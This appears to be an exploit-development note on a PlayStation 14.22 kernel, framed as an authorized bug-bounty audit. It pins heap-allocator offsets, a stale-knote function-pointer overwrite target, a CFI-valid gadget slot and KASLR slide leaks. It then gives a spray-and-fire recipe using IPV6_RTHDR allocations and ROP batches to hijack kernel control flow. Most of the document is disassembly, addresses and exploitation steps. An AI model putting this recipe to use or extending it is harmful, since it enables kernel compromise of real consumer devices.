# F7 groom knobs + self-verify reads — PINNED against kernel.elf (14.22), with the read-recipe GAP

2026-12-16 · rizin 0.9.1 on `14.22/kernel.elf` (base `0xffffffff80210000`). Authorized Sony HackerOne
kernel audit, static only. All addresses are **unslid 14.22**; running = static + SLIDE
(`0xB62C8F0` the boot in `finding-kaslr-slide.md`, but re-leak every cycle — see §6).

---

## VERDICT (two parts)

1. **Every struct offset the self-verify loop needs is PINNED by disassembly** (§1–§4 below): the per-CPU
   magazine layout, the 256-zone derivation, the knote→O path, the O+0x38 verify target, and the exact
   plant value to compare against. HIGH confidence — read straight out of `uma_zalloc_arg`,
   `uma_zfree_arg`, `malloc`, dce `f_attach`, `knlist_add`, and the CFI slot.

2. **The premise "F12-read these kernel VAs" is NOT met by the current toolkit.** `read_memory`/`read32`
   (`src/native/boot.js:36`) is the **WebKit userland** ARW (CSS-string carrier) — it reads the
   WebProcess address space only. **F12 (PF_ROUTE RTM_GET) is a *fixed-source* kernel-stack over-read**,
   not an addressable read: it deposits a fixed window of adjacent kernel **stack** into our userland
   reply buffer (slide + a few DMAP pointers), nothing else. There is **no primitive today that returns
   the bytes at an attacker-chosen kernel heap VA** (cache `R.cnt`, `L.cnt`, or `O+0x38`). mdbg `cmd 0x21`
   was re-confirmed **own-user-memory only** (`finding-mdbg-debug-rwmem.md` correction); the GPU stale-PTE
   read returns one *reclaimed physical page*, not an address you pick; the only single-deref kernel read
   that exists (gadget `0x806377a0`) is **fire-gated** (circular for a *pre*-fire verify).

   ⇒ The ideal closed-loop "F12-read `R.cnt`/`L.cnt`/`O+0x38`, decide, then fire" **cannot run as written.**
   §5 gives the exact minimal unlock and the honest open-loop fallback that needs no kernel read.

The table below is therefore delivered as a **ready-to-fire recipe for the moment an addressable kernel
read lands**, plus the fallback for today.

---

## §1 — Per-CPU magazine cache for the 256 zone (F7's dce softc zone)

**Cache base = `zone + 0x180 + curcpu*0x40`** — CONFIRMED in BOTH primitives:

`uma_zalloc_arg` (`0xffffffff806446e0`):
```
80644720  cdqe                                 ; rax = curcpu  (gs:[0x34] earlier)
80644730  shl   rax, 0x06                       ; curcpu * 64
8064473e  lea   r14, [rbx + rax*1 + 0x180]      ; r14 = cache = zone(rbx) + 0x180 + curcpu*0x40
8064477b  mov   r12, [r14]                       ; r12 = *(cache+0x00) = R-bucket ptr
8064477e  mov   rax, [r14+0x08]                  ; rax = *(cache+0x08) = L-bucket ptr
```
`uma_zfree_arg` (`0xffffffff80644f20`): `shl rbx,0x06` + `mov rdi,[r13+rbx*1+0x180]` and
`lea rax,[r13+0x180]` (r13 = zone). **Same `+0x180`, same `*0x40` stride.** (“+0x180” and “+384” are the
same number — resolved.)

The cache slots `cache+0x00`/`cache+0x08` hold **pointers** to two bucket structs (dereference required).

**LIFO bucket L** (popped FIRST), from the alloc fast path:
```
80644787  movzx ecx, word [rax+0x10]            ; L.cnt      = *(L + 0x10)   (u16)
80644790  dec ecx ; mov word [rax+0x10], cx     ; L.cnt--
80644799  mov r13, [rax + rcx*8 + 0x18]         ; item = L.items[cnt] ; L.items[] = L + 0x18
```
**RANDOM bucket R** (drawn only if `cnt >= floor`), from the alloc fast path:
```
806447b0  movzx eax, word [r12+0x02]            ; R.cnt      = *(R + 0x02)   (u16)
806447bf  cmp   ax,  word [r12+0x04]            ; R.floor    = *(R + 0x04)   (u16)
806447c5  jb    0x80644880                       ; if R.cnt < R.floor -> SKIP R (refill L); DO NOT draw
          ... percpu CSPRNG byte (table 0x8373a950, 61B/cpu, refill 0x80e0fc00) ...
80644823  movzx eax, byte[r15+rax+0x29] ; div cx ; idx = rng_byte % R.cnt
80644834  mov   r13, [r12 + rax*8 + 0x10]       ; item = R.items[idx] ; R.items[] = R + 0x10
          ... swap R.items[idx] <- R.items[cnt-1]; R.cnt-- ...   (shadow/key array at R + 0x08)
```

### Bucket field table (u16 counts) — PINNED
| field | VA to read | width | meaning |
|---|---|---|---|
| `cache` | `zone256 + 0x180 + N*0x40` | — | per-CPU cache for core **N** |
| `R_ptr` | `*(cache + 0x00)` | 8 | pointer to RANDOM bucket |
| `L_ptr` | `*(cache + 0x08)` | 8 | pointer to LIFO bucket |
| `R.entries` (cap) | `*(R_ptr + 0x00)` | u16 | never overflow past this |
| **`R.cnt`** | `*(R_ptr + 0x02)` | u16 | live count in R |
| **`R.floor`** | `*(R_ptr + 0x04)` | u16 | draw from R only if `cnt>=floor` |
| R.shadow/key | `*(R_ptr + 0x08)` | 8 | parallel validation array |
| R.items[i] | `*(R_ptr + 0x10 + i*8)` | 8 | slot values |
| **`L.cnt`** | `*(L_ptr + 0x10)` | u16 | live count in L (pop target) |
| L.entries (cap) | `*(L_ptr + 0x12)` | u16 | |
| L.items[i] | `*(L_ptr + 0x18 + i*8)` | 8 | slot values |

**Note the double indirection:** core-N knobs need **two** kernel reads (cache slot → bucket struct). Any
“read R.cnt” is really `R.cnt = *(*(zone256+0x180+N*0x40) + 0x02)`.

### Finding the 256-zone base `zone256` — PINNED derivation (`malloc`, `0xffffffff80e34bd0`)
Small-alloc path (`size <= *(0x82e3c8f0)=0x10000`):
```
80e34c92  lea rax, [0xffffffff8400b460]          ; kmemsize[]  (byte: size -> size-class idx)
80e34ca2  movzx r14d, byte [r14 + rax]            ; idx = kmemsize[size]     (size=0x98 for dce softc)
80e34cb8  lea rdx, [0xffffffff82e3c390]           ; kmemzones[] base
80e34cd3  shl ecx, 0x04   (ecx = idx*3 << 4)      ; idx*48  (48-byte kmemzones stride)
80e34ce2/e8 add rsi,rdx ; add rsi,rcx             ; rsi = kmemzones + voff + idx*48
80e34cf1  mov rbx, [rsi + rax*8]                  ; zone = *(kmemzones + voff + idx*48 + sub*8)
80e34cfa  call 0xffffffff806446e0                 ; uma_zalloc_arg(zone, ...)
```
So `zone256 = *(0xffffffff82e3c390 + voff + kmemsize[0x98]*48 + sub*8)` (`voff`/`sub` are the M_ZERO/
mz selector; for the normal `M_WAITOK` dce softc path `sub` = `*(type+0x08)`-derived, `voff`=0x20 base).
**Globals (add SLIDE):** `kmemsize = 0x8400b460`, `kmemzones = 0x82e3c390`, `kmem/large cutoff
= 0x82e3c8f0 (=0x10000)`. Secure-UMA flag `0x81d01e10==1` (global ON), CSPRNG `0x8373a950`.

Cleaner runtime alternative to the static formula: read `zone256` straight out of **any** live 256-zone
object's slab back-pointer (`obj_kva & ~0x3fff` → slab header → keg/zone) — but that also needs an
addressable kernel read (§5). Open-loop fallback uses neither (§5).

---

## §2 — knote → O_kva path + O struct offsets (dce softc, 152 B, 256 zone)

dce `f_attach` (`0xffffffff80e76370`), reached on the FIRST `EV_ADD(ident, DCE_FILTER)`:
```
80e7638a  movsxd rbx, [rax+0xbc]                 ; rbx = pid           (proc->p_pid @ proc+0xbc)
80e76396  mov   [rdi+0x70], rbx                  ; kn+0x70 = pid
80e763a9  call  0x808a1400                        ; O = dce_lookup_by_pid(pid)   (rax = O_kva)
80e763b7  add   rax, 0x30                          ; rax = O + 0x30  (the knlist sub-struct)
80e763c3  call  0x8051c6d0                         ; knlist_add(O+0x30, kn, 0)
```
The FIRE site (`kqueue_register` `0x8051ac90`, re-EV_ADD of the stale knote;
`finding7-gate2-cfi-triage.md`) reads the knote's stored knlist back-pointer:
```
8051b31f  mov r15, [r13+0x10]                     ; r13 = kn ; r15 = kn->kn_knlist = O + 0x30
8051b328  mov rbx, [r15+0x08]                     ;        = *(O+0x38) = kl_lock   [CONTROLLED]
8051b346  mov rdi, [r15+0x28]                     ;        = *(O+0x58) = kl_lockarg[CONTROLLED]
8051b34a  call rbx
```
⇒ **`kn->kn_knlist` at `kn + 0x10` holds `O + 0x30`.** Recover the softc:
> **`O_kva = *(kn + 0x10) − 0x30`**

(The brief's “`kn_hook = O_kva`” is imprecise: the field the kernel actually derefs is `kn+0x10`
(kn_knlist) = `O+0x30`, so subtract 0x30.)

**Reaching `kn` from userland** (all kernel VAs → need §5 read): `kqueue fd → file->f_data = struct
kqueue → kq_knhash[ hashindex(ident) ] (or kq_knlist[fd]) → SLIST of struct knote → match
kn_id==ident, kn_filter==DCE_FILTER(0xfff3) → kn_kva`. The dce filter is `f_isfd=0`, so the knote lives in
the **hashed** list `kq_knhash` keyed by `kn_id = (6<<48)|1`. Confirmed knote fields: `kn+0x10` kn_knlist,
`kn+0x36`(bit `0x20` set by attach) kn_status/flags, `kn+0x70` = pid.

---

## §3 — O struct (knlist sub-struct) offsets + the verify target — PINNED

`knlist_add` (`0xffffffff8051c6d0`, called with `r14 = knl = O+0x30`) shows the full sub-struct:
```
8051c70e  mov rdi, [r14+0x28]   ; kl_lockarg  = *(O+0x58)
8051c712  call r15              ; r15 = [r14+0x08] = kl_lock = *(O+0x38)     <-- FIRE on ADD
8051c715  mov rax,[r14]; mov [rbx+8],rax; mov [r14],rbx   ; SLIST head @ O+0x30
8051c71f  mov r15, [r14+0x10]   ; kl_unlock   = *(O+0x40)
8051c737  call r15              ; kl_unlock(kl_lockarg)                      <-- also fires
```
| O offset | field | role in fire |
|---|---|---|
| `O+0x30` | kl_list (SLIST head) | — |
| **`O+0x38`** | **kl_lock fptr** | **VERIFY TARGET** (CFI-checked, then `call`) |
| `O+0x40` | kl_unlock fptr | 2nd indirect call (set to a CFI-valid `ret` slot to suppress) |
| **`O+0x58`** | **kl_lockarg** | the `rdi` passed to both — point at userland arming buf (SMAP off) |

dce softc is `malloc(0x98=152, M_WAITOK)` → kmemsize[152] → **256 zone** (152 > 128, ≤ 256). Matches every
prior finding; the 0x58-wide knlist sub-struct fits inside the 152-byte body (0x30..0x58+... < 0x98).

### The exact value the verify compares against
The plant we write into `O+0x38` is the **CFI-valid slot** that tail-jmps to the read/write gadget:
```
804699e0  e9 bb dd 1c 00   jmp 0xffffffff806377a0     ; slot -> gadget (verified)
806377a4  mov rcx,[rdi+0x18]
806377a8  mov rax,[rdi]
806377ab  mov rcx,[rcx+0x88]
806377b2  mov [rax+0x10],rcx           ; writes *(rdi+0x18)->..88 into *(rdi)+0x10 ; rdi=kl_lockarg
806377b7  ret
```
> **WRITE_STUB (plant value) = `0x804699e0 + SLIDE`.**
> **Verify condition:** `*(O_kva + 0x38) == 0x804699e0 + SLIDE` ⇒ OUR content landed ⇒ FIRE is clean.
> Anything else (foreign/companion `0xD0` pktopts content) ⇒ DO NOT FIRE.
CFI range: `(0x8046d260 − T) >>3 ≤ 0x8ca` ⇒ slot ∈ `0x80468c10..0x8046d260`; `0x804699e0` is in range ✓.

---

## §4 — What the verify loop would read each cycle (if an addressable read existed)
| # | datum | VA (unslid; +SLIDE at runtime) | width | purpose |
|---|---|---|---|---|
| 1 | SLIDE | PF_ROUTE over-read `author+0xa8` − `GUARD_UNSLID(0x83b5c310)` | — | re-leak every cycle (§6) |
| 2 | `zone256` | `*(0x82e3c390 + voff + kmemsize[0x98]*48 + sub*8)` | 8 | magazine base |
| 3 | `R_ptr` | `*(zone256 + 0x180 + N*0x40 + 0x00)` | 8 | core-N random bucket |
| 4 | `L_ptr` | `*(zone256 + 0x180 + N*0x40 + 0x08)` | 8 | core-N LIFO bucket |
| 5 | `R.cnt` | `*(R_ptr + 0x02)` | u16 | lottery denominator |
| 6 | `R.floor` | `*(R_ptr + 0x04)` | u16 | draws available = `R.cnt−floor` |
| 7 | `R.entries` | `*(R_ptr + 0x00)` | u16 | overflow ceiling (never exceed) |
| 8 | `L.cnt` | `*(L_ptr + 0x10)` | u16 | must be 0 before spraying R |
| 9 | `O_kva` | `*(kn+0x10) − 0x30` | 8 | softc base |
| 10 | **verify** | `*(O_kva + 0x38) == 0x804699e0+SLIDE` | 8 | fire gate |

Core N = **9** (pin R to core 9; WebProcess cpuset = `{9,11,13,14,15}`, `cpuset_setaffinity` works —
`finding-f7-knote-fire-dead.md`).

---

## §5 — The read-recipe reality + the honest fallback

**What F12 actually gives (fixed-source, per `src/poc/payload.f12.js`, `dce_f12reclaim.js`):** issue
`socket(PF_ROUTE)`+`setsockopt(SO_USELOOPBACK)`+`write(RTM_GET)`+`recvfrom` as a ROP batch; the oversized
`RTA_AUTHOR` sockaddr (`sa_len=0xff`) makes `rtsock_msg_buffer` bcopy 0x100 bytes of adjacent kernel
**stack** into the echoed AUTHOR field. From the reply (read with userland `read32`/`stage_view`):
- `author+0xa8` = `&__stack_chk_guard` ⇒ **SLIDE** (§6).
- `author+0x88` = freed 2048-zone reply-buf DMAP VA; `author+0x90` = size; `author+0x98/0xa0` = **our
  `struct socket*` DMAP VA**. Plus DMAP_BASE.

That is the **entire** kernel-read surface. It is a *fixed* window of one function's stack — it cannot be
pointed at `zone256`, `R_ptr`, `L_ptr`, `kn`, or `O+0x38`. `read_memory` is userland-only. Therefore reads
#2–#10 above **are not executable today**.

**Minimal unlock (what turns the closed loop on):** an addressable kernel read that returns bytes at a
chosen VA. The nearest candidate is the fire gadget `0x806377a0` used in its **read direction**
(`finding-f12-ucred-bridge.md`: set `kl_lockarg` so it copies `*(X+0x88)` to a userland dest) — but that
is **fire-gated**, so it can read O+0x38 only *after* a successful fire, which is exactly what the pre-fire
verify is trying to avoid. It is usable as a *post-first-fire* read to bootstrap (fire once to leak, then
decide), but not as a cold pre-fire gate. A genuine standalone kernel read (new bug, or an ungated
debug/sysctl leak) is the real unlock; until then, treat read #10 as unavailable.

**Open-loop fallback that needs NO kernel read (today's realistic path):**
1. Pin R to core 9. `cpuset_setaffinity(9)` (works).
2. **Drain L to 0 blindly:** L.entries cap is small; do a bounded alloc/free burst that empties the LIFO
   (alloc until the fast path must refill — `L.cnt→0`) without live knobs. Count is bounded by the static
   256-zone bucket size (`R.entries`/`L.entries`, re-derivable from the uz_bucket table at `0x81d01f50`;
   context values cap≈61, wm≈11).
3. **Spray exactly a conservative `K` controlled 152-B arms** (K below the known floor-gap so R never
   underflows and never overflows R.entries). Each arm = a fresh `socket()`+`setsockopt(IPV6_RTHDR,152)`
   whose RTHDR body plants `O+0x38 = 0x804699e0+SLIDE`, `O+0x58 = userland arm VA`,
   `O+0x40 = a CFI-valid ret slot`. (Caveat `finding-f7-knote-fire-dead.md`: the RTHDR path also does an
   uncontrolled `malloc(0xD0)` 256-zone companion first — keep K lean; the WebProcess OOMs on heavy
   sprays.)
4. **Fire and read the OUTCOME, not the pre-state:** aim fire-1's gadget write at a **userland scratch**
   (SMAP off) so a clean plant produces an observable marker in our own memory (read with `read32`) and a
   foreign plant either (a) panics (foreign non-CFI fptr) or (b) no-ops. This converts "verify-before-fire"
   into "detect-at-fire": a marker ⇒ HIT; silence+survive ⇒ miss (re-arm); panic ⇒ foreign (the residual
   lottery loss the arb-read would have eliminated). Expected: the prior ~2-boots-per-HIT, not 0 %.

So: **offsets are ready; the 0 %-panic closed loop is blocked solely on an addressable kernel read.** This
is the single decisive dependency to report to Main.

---

## §6 — Slide re-leak each iteration: CONFIRMED imperative-capable
The PF_ROUTE over-read is already a self-contained ROP batch (`payload.f12.js: poc_run`/`poc_main`):
`socket→setsockopt→write→nanosleep→recvfrom` with fd-forwarding, reply read from the stage. The imperative
multi-batch loop (`finding-imperative-call-fix.md`: batch-N built in JS from batch-(N−1) results, same
validated `c1`, clean return) runs an arbitrary number of these per boot. So re-leaking SLIDE at the top of
every groom cycle (`SLIDE = leaked(author+0xa8) − 0x83b5c310`, validate `&0x3fff` / guard magic) is a
cheap, crash-free, per-iteration op. **No step need ride a stale slide** — the one robustness property that
actually works today. (Caveat: the guard global `0x83b5c310` and all §1–§4 RVAs are 14.22; the
14.22→14.00 shift is unproven — re-anchor any absolute against a same-boot leak, per `finding-kaslr-slide.md`.)

---

## Evidence index (all re-disassembled 2026-12-16, `14.22/kernel.elf`)
- cache `zone+0x180+cpu*0x40`, R/L field offsets: `uma_zalloc_arg 0x806446e0`, `uma_zfree_arg 0x80644f20`.
- `zone256` derivation + globals: `malloc 0x80e34bd0` (`kmemsize 0x8400b460`, `kmemzones 0x82e3c390`,
  cutoff `0x82e3c8f0`).
- knote→O: dce `f_attach 0x80e76370` (`kn+0x70=pid`, `O=dce_lookup 0x808a1400`, `add 0x30`,
  `knlist_add 0x8051c6d0`); FIRE site `0x8051b31f` (`kn+0x10 = O+0x30`).
- O sub-struct O+0x38/0x40/0x58: `knlist_add 0x8051c6d0` body.
- verify value: slot `0x804699e0 → jmp 0x806377a0`; gadget body `0x806377a0`; CFI base `0x8046d260`.
- read reality: `read_memory` `src/native/boot.js:36` (userland ARW); F12 `src/poc/payload.f12.js`;
  `finding-mdbg-debug-rwmem.md` (cmd 0x21 own-user only); `finding-f12-ucred-bridge.md` (fire-gated read).
